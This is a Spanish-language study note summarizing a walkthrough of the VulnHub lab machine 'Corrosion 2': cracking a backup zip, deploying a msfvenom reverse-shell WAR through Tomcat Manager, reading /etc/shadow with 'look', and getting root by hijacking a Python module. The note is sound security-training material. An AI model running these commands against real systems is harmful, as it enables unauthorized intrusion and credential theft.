---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/corrosion-2,745/"
formato: máquina
leido: 
aliases:
  - VulnHub Corrosion 2
  - Corrosion 2
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-corrosion2

## De qué va

Máquina **Corrosion 2** de VulnHub (Linux, Fácil). Cadena **web → root**: **Tomcat** con un backup crackeado da deploy de WAR, `look` filtra `/etc/shadow`, y el root es **hijacking de módulo Python**.

## Cadena en una línea

Tomcat 8080 → `dirb` halla `backup.zip` → `zip2john` → `@administrator_hi5` → `tomcat-users.xml` con `admin:melehifokivai` → **Tomcat Manager** deploy de WAR (`msfvenom`) → shell tomcat → `ssh jaye` (reúso) → nota: `look` lee archivos → `look '' /etc/shadow` → crack del hash de `randy` → `ssh randy` → `sudo randombase64.py` importa `base64` → **module hijacking** (edito `base64.py` escribible) → `root`.

## Foothold — Tomcat WAR

> **Técnica:** [[Apache Tomcat - deploy de WAR malicioso]] · [[Cracking de hashes - matriz de referencia]] (zip2john) · [[msfvenom]]
>
> 1. `backup.zip` (en 8080) → `zip2john` → `@administrator_hi5`; dentro, `tomcat-users.xml` → `admin:melehifokivai`.
> 2. **Tomcat Manager:** subo `msfvenom -p java/jsp_shell_reverse_tcp ... -f war` y accedo a `/revshell/`.
> 3. **Confirma:** shell tomcat; `ssh jaye` con `melehifokivai` (reúso).

^foothold

## Lateral — look lee /etc/shadow

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[look - lectura de archivos privilegiados]] · [[Cracking de hashes - matriz de referencia]]
>
> 1. Una nota indica abusar de `look` (SUID/sudo) para leer archivos: `look '' /etc/shadow` → hash de `randy`.
> 2. `john` + rockyou → `07051986randy`. `ssh randy`.
> 3. **Confirma:** `user.txt`.

^lateral

## Root — hijacking de módulo Python

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Python - hijacking de módulo importado]]
>
> 1. `sudo -l` → `randy` corre `randombase64.py` como root; el script hace `import base64`.
> 2. `/usr/lib/python3.8/base64.py` es **escribible**: le agrego `import os; os.system("/bin/bash")`.
> 3. `sudo /usr/bin/python3.8 /home/randy/randombase64.py` → shell root.
> 4. **Confirma:** `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Apache Tomcat - deploy de WAR malicioso]] · [[Python - hijacking de módulo importado]] · [[look - lectura de archivos privilegiados]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-corrosion2`)
- [ ] Candidato a zettel: **hijacking de módulo Python** — un `sudo python script.py` que importa un módulo cuyo `.py` es escribible → RCE root. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **`look`/`sort`/`head` SUID** para leer `/etc/shadow` (GTFOBins de lectura).

## Notas

Tres pasos de referencia. El **WAR en Tomcat Manager** es el RCE canónico cuando tenés creds del manager. El **module hijacking** de Python es el privesc más transferible: si el módulo importado por un script de sudo es escribible, inyectás ahí (más general que el PATH hijacking de binarios).
